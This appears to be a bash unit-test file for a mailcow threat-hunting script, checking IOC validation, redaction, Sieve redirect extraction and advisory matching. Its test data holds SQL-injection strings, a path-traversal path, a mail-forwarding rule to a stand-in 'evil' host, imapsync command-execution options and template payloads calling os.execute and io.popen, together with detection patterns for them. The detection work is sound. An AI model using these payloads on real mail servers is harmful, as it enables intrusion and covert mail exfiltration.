#!/usr/bin/env bash
# Unit tests for the pure helpers in mailcow-threat-hunt.sh. No root, docker or mailcow needed.
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SCRIPT="$HERE/../mailcow-threat-hunt.sh"
PASS=0; FAIL=0

ok(){ PASS=$((PASS+1)); printf 'ok   %s\n' "$1"; }
ko(){ FAIL=$((FAIL+1)); printf 'FAIL %s\n     expected: %s\n     actual:   %s\n' "$1" "$2" "$3"; }
eq(){ [ "$2" = "$3" ] && ok "$1" || ko "$1" "$2" "$3"; }

# add_ioc calls die (exit) on bad input, so each case runs in a subshell
ioc_rc(){ ( source "$SCRIPT"; add_ioc "$1" ) >/dev/null 2>&1; echo $?; }

# shellcheck source=../mailcow-threat-hunt.sh
source "$SCRIPT"

# --- add_ioc: accepted types land in the right array
add_ioc "domain:c2.example.net";        eq "domain accepted"        "c2.example.net" "${IOC_DOMAINS[0]}"
add_ioc "ip:203.0.113.7";               eq "ipv4 accepted"          "203.0.113.7" "${IOC_IPS[0]}"
add_ioc "ip:2001:db8::1";               eq "ipv6 accepted"          "2001:db8::1" "${IOC_IPS[1]}"
add_ioc "HASH:ABCDEF0123456789ABCDEF0123456789"; eq "md5 lowercased" "abcdef0123456789abcdef0123456789" "${IOC_HASHES[0]}"
add_ioc "string:a:b:c";                 eq "string keeps colons"    "a:b:c" "${IOC_STRINGS[0]}"
add_ioc "mtime:2020-01-01 00:00:00";    eq "mtime accepted"         "2020-01-01 00:00:00" "${IOC_FORGED_MTIMES[0]}"
add_ioc "allow-argv0:/a=/b";            eq "allow-argv0 accepted"   "/a=/b" "${ALLOW_ARGV0[0]}"

# --- add_ioc: rejected input exits 1 (values reach SQL, regexes and find)
eq "no type rejected"           1 "$(ioc_rc 'nocolon')"
eq "empty value rejected"       1 "$(ioc_rc 'ip:')"
eq "unknown type rejected"      1 "$(ioc_rc 'foo:bar')"
eq "SQL in ip rejected"         1 "$(ioc_rc "ip:1.2.3.4' OR '1'='1")"
eq "SQL in account rejected"    1 "$(ioc_rc "account:a' OR 1=1 -- ")"
eq "bad domain rejected"        1 "$(ioc_rc 'domain:-bad-.example')"
eq "relative path rejected"     1 "$(ioc_rc 'path:usr/bin/x')"
eq "port 0 rejected"            1 "$(ioc_rc 'port:0')"
eq "port 70000 rejected"        1 "$(ioc_rc 'port:70000')"
eq "short hash rejected"        1 "$(ioc_rc 'hash:abc')"
eq "hookname with slash rejected" 1 "$(ioc_rc 'hookname:a/b')"
eq "bad mtime rejected"         1 "$(ioc_rc 'mtime:2020-13-45 99:00:00')"
eq "valid port accepted"        0 "$(ioc_rc 'port:4444')"

# --- ere escapes every regex metacharacter
eq "ere escapes dots"           '203\.0\.113\.7' "$(ere '203.0.113.7')"
eq "ere escapes metachars"      'a\|b\(c\)\*\$' "$(ere 'a|b(c)*$')"
printf 'x a|b(c)*$ y\n' > "${TMPDIR:-/tmp}/mcth_ere.$$"
eq "ere pattern matches literal" 1 "$(grep -cE "$(ere 'a|b(c)*$')" "${TMPDIR:-/tmp}/mcth_ere.$$")"
rm -f "${TMPDIR:-/tmp}/mcth_ere.$$"

# --- safe keeps file names inside the evidence tree
eq "safe strips separators"     '.._.._etc_passwd' "$(safe '../../etc/passwd')"
eq "safe strips shell chars"    'a_b_c_d' "$(safe 'a;b$c d')"

# --- sieve_redirects returns only real redirect targets
SIEVE='require ["copy"];
# redirect "commented@example.org";
if header :contains "from" "boss@example.org" { fileinto "Boss"; }
redirect :copy "exfil@evil.example";
/* redirect "blockcomment@example.org"; */
if true { redirect "second@evil.example"; }
vacation "redirect \"notreal@example.org\" text";'
eq "sieve redirects" "exfil@evil.example second@evil.example" "$(printf '%s\n' "$SIEVE" | sieve_redirects | tr '\n' ' ' | sed 's/ $//')"
eq "sieve without redirect" "" "$(printf 'fileinto "Junk";\n' | sieve_redirects)"

# --- proc_net_tcp decodes the kernel table with POSIX awk (mawk has no strtonum)
TCP='  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 0100007F:0019 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 1111 1 0 100 0 0 10 0
   1: 0200A8C0:D431 0771CBCB:01D1 01 00000000:00000000 00:00000000 00000000     0        0 2222 1 0 20 4 30 10 -1'
eq "proc_net_tcp skips listeners, decodes ESTAB" \
   "$(printf 'dovecot-mailcow\tESTAB\t192.168.0.2:54321\t203.203.113.7\t465\t2222')" \
   "$(printf '%s\n' "$TCP" | proc_net_tcp dovecot-mailcow)"
if command -v mawk >/dev/null 2>&1; then
  eq "proc_net_tcp under mawk" "465" "$(printf '%s\n' "$TCP" | sed 's/^/ /' | ( awk(){ mawk "$@"; }; proc_net_tcp x ) | cut -f5)"
fi

# --- html_esc neutralises markup in attacker-controlled fields
eq "html_esc" '&lt;script&gt;alert(&quot;x&quot;)&lt;/script&gt; &amp; &#39;' "$(printf '%s' '<script>alert("x")</script> & '"'" | html_esc)"

# --- the imapsync command-option pattern catches JSON (2026-11+) and legacy strings, and not benign options
rce(){ printf '%s' "$1" | gq -iE "(^|[^a-z0-9])-*($IMAPSYNC_RCE_OPTS)([^a-z0-9]|$)" && echo hit || echo miss; }
eq "rce json pipemess"      hit  "$(rce '[{"o":"pipemess","v":"sh -c id"}]')"
eq "rce legacy --PIPEMESS"  hit  "$(rce '--PIPEMESS cat --skipsize')"
eq "rce oauthrefreshcmd1"   hit  "$(rce '--oauthrefreshcmd1=/tmp/x')"
eq "rce benign maxage"      miss "$(rce '[{"o":"maxage","v":"30"},{"o":"subscribeall","v":""}]')"
eq "rce benign log option"  miss "$(rce '--nolog --log')"

# --- redact_vertical masks secret columns of \G dumps and keeps everything else
ROWS='*************************** 1. row ***************************
       username: admin
       password: {BLF-CRYPT}$2y$10$abcdefghijklmnop
        api_key: 0123456789ABCDEF
      password1: NULL
oauth_client_secret: s3cr3t
    description: password: in a description'
eq "redact keeps names"        "       username: admin" "$(printf '%s\n' "$ROWS" | redact_vertical | sed -n 2p)"
eq "redact masks password"     "       password: <redacted, 34 chars>" "$(printf '%s\n' "$ROWS" | redact_vertical | sed -n 3p)"
eq "redact masks api_key"      "        api_key: <redacted, 16 chars>" "$(printf '%s\n' "$ROWS" | redact_vertical | sed -n 4p)"
eq "redact leaves NULL"        "      password1: NULL" "$(printf '%s\n' "$ROWS" | redact_vertical | sed -n 5p)"
eq "redact masks oauth secret" "oauth_client_secret: <redacted, 6 chars>" "$(printf '%s\n' "$ROWS" | redact_vertical | sed -n 6p)"
eq "redact ignores values"     "    description: password: in a description" "$(printf '%s\n' "$ROWS" | redact_vertical | sed -n 7p)"
eq "redact_conf masks"         "DBPASS=<redacted> API_KEY=<redacted> DOVECOT_MASTER_USER=ops SQL_PORT=127.0.0.1:13306" \
   "$(printf 'DBPASS=x1\nAPI_KEY=k\nDOVECOT_MASTER_USER=ops\nSQL_PORT=127.0.0.1:13306\n' | redact_conf | tr '\n' ' ' | sed 's/ $//')"
eq "redact_conf masks root and webhook" "DBROOT=<redacted> WATCHDOG_NOTIFY_WEBHOOK=<redacted> WATCHDOG_NOTIFY_WEBHOOK_BODY=<redacted> DBNAME=mailcow" \
   "$(printf 'DBROOT=r00t\nWATCHDOG_NOTIFY_WEBHOOK=https://hooks.example/abc\nWATCHDOG_NOTIFY_WEBHOOK_BODY=x\nDBNAME=mailcow\n' | redact_conf | tr '\n' ' ' | sed 's/ $//')"

# --- is_public_addr separates routable addresses and networks from private ones
pub(){ is_public_addr "$1" && echo public || echo private; }
eq "public v4"           public  "$(pub 203.0.113.7)"
eq "public any network"  public  "$(pub 0.0.0.0/0)"
eq "private 10/8"        private "$(pub 10.1.2.3)"
eq "private 172.16/12"   private "$(pub 172.22.1.1/32)"
eq "public 172.32"       public  "$(pub 172.32.0.1)"
eq "loopback"            private "$(pub 127.0.0.1)"
eq "ula v6"              private "$(pub fd4d:6169:6c63:6f77::1)"
eq "empty"               private "$(pub '')"
eq "bracketed v6 loopback" private "$(pub '[::1]/128')"

# --- dovecot_acl_grants drops the owner, comments and negative rights
ACL='owner lrwstipekxa
# comment
user=bob@example.org lr
anyone lr
-authenticated r
group=mcg_3 lrs'
eq "acl grants" "user=bob@example.org:lr anyone:lr group=mcg_3:lrs" "$(printf '%s\n' "$ACL" | dovecot_acl_grants | tr '\t' ':' | tr '\n' ' ' | sed 's/ $//')"

# --- compose_images maps each service to its image at any indentation
COMPOSE='x-db: &v DB=1
services:
    mysql-mailcow:
      image: mariadb:10.11
      environment:
        - TZ=UTC
    dovecot-mailcow:
      image: "ghcr.io/mailcow/dovecot:2.3.21.1-5" # pinned
volumes:
  vmail-vol-1:'
eq "compose images" "mysql-mailcow=mariadb:10.11 dovecot-mailcow=ghcr.io/mailcow/dovecot:2.3.21.1-5" \
   "$(printf '%s\n' "$COMPOSE" | compose_images | tr '\t' '=' | tr '\n' ' ' | sed 's/ $//')"
eq "compose images 2-space" "web=nginx:1" "$(printf 'services:\n  web:\n    image: nginx:1\n    ports:\n      - 80\n' | compose_images | tr '\t' '=')"

# --- footer_tags drops mailcow's documented placeholders and returns everything else rspamd would have evaluated
ft(){ printf '%s' "$1" | footer_tags; }
eq "footer placeholders only"   "" "$(ft '<p>{= from_name =} {=auth_user=}</p>
Tel. {= phone =}')"
eq "footer without tags"        "" "$(ft '<style>a{color:red}</style> 100% {{ not_a_tag }}')"
eq "footer conditional"         "{% if phone %} {% endif %}" "$(ft '{% if phone %}Tel. {= phone =}{% endif %}' | tr '\n' ' ' | sed 's/ $//')"
eq "footer expression"          "{= from_name .. 'x' =}" "$(ft "a {= from_name .. 'x' =} b")"
eq "footer tag across lines"    "{% macro p(a=1) %}" "$(ft '{% macro
p(a=1) %}')"
eq "footer unterminated tag"    "{% if x" "$(ft 'text {% if x')"
eq "footer empty input"         "" "$(ft '')"
if command -v mawk >/dev/null 2>&1; then
  eq "footer_tags under mawk"   "{% endif %}" "$(printf '{= a =}{%% endif %%}' | ( awk(){ mawk "$@"; }; footer_tags ))"
fi

# --- footer_runs_code separates command execution from conditional signature text
frc(){ printf '%s' "$1" | footer_tags | footer_runs_code && echo code || echo text; }
eq "footer macro default"       code "$(frc '{% macro p(a=os.execute("id")) %}{% endmacro %}')"
eq "footer trimmed macro"       code "$(frc '{%- MACRO p(a=1) -%}{%- endmacro -%}')"
eq "footer filter block"        code "$(frc '{% filter pad(io.popen("id")) %}x{% endfilter %}')"
eq "footer expression call"     code "$(frc '{= os.execute("id") =}')"
eq "footer load without parens" code "$(frc '{= load "x" =}')"
eq "footer conditional is text" text "$(frc '{% if phone %}Tel. {= phone =}{% endif %}')"
eq "footer quoted name is text" text "$(frc '{% if from_domain == "io.example" %}x{% endif %}')"
eq "footer placeholder is text" text "$(frc '{= from_name =}')"

# --- mc_release and mc_affected compare the installed release with the advisory table
eq "release from tag"           "2026-11b" "$(mc_release 2026-11b)"
eq "release from describe"      "2026-07" "$(mc_release 2026-07-14-g1a2b3c4d)"
eq "release from bare commit"   "" "$(mc_release 1a2b3c4d)"
eq "release empty"              "" "$(mc_release '')"
adv_has(){ grep -qF "|$2|" < <(mc_affected "$1") && echo affected || echo fixed; }
eq "footer flaw before 2026-11" affected "$(adv_has 2026-10 CVE-2026-125757)"
eq "footer flaw letter release" affected "$(adv_has 2026-09a CVE-2026-125757)"
eq "footer flaw in 2026-11"     fixed    "$(adv_has 2026-11 CVE-2026-125757)"
eq "footer flaw in 2026-11b"    fixed    "$(adv_has 2026-11b CVE-2026-125757)"
eq "letter fix, plain release"  affected "$(adv_has 2026-07 GHSA-5928-v56c-g8x5)"
eq "letter fix, same letter"    fixed    "$(adv_has 2026-07a GHSA-5928-v56c-g8x5)"
eq "December fixes on 2026-11b" 5 "$(mc_affected 2026-11b | wc -l | tr -d ' ')"
eq "future release"             0 "$(mc_affected 2099-01 | wc -l | tr -d ' ')"
eq "advisory rows well formed"  0 "$(mc_advisories | grep -cvE '^20[0-9]{2}-[0-9]{2}[a-z]?\|(critical|high|medium|low)\|(CVE-[0-9]{4}-[0-9]+|GHSA(-[0-9a-z]{4}){3})\|[^|]+$')"

printf '\n%d passed, %d failed\n' "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ]
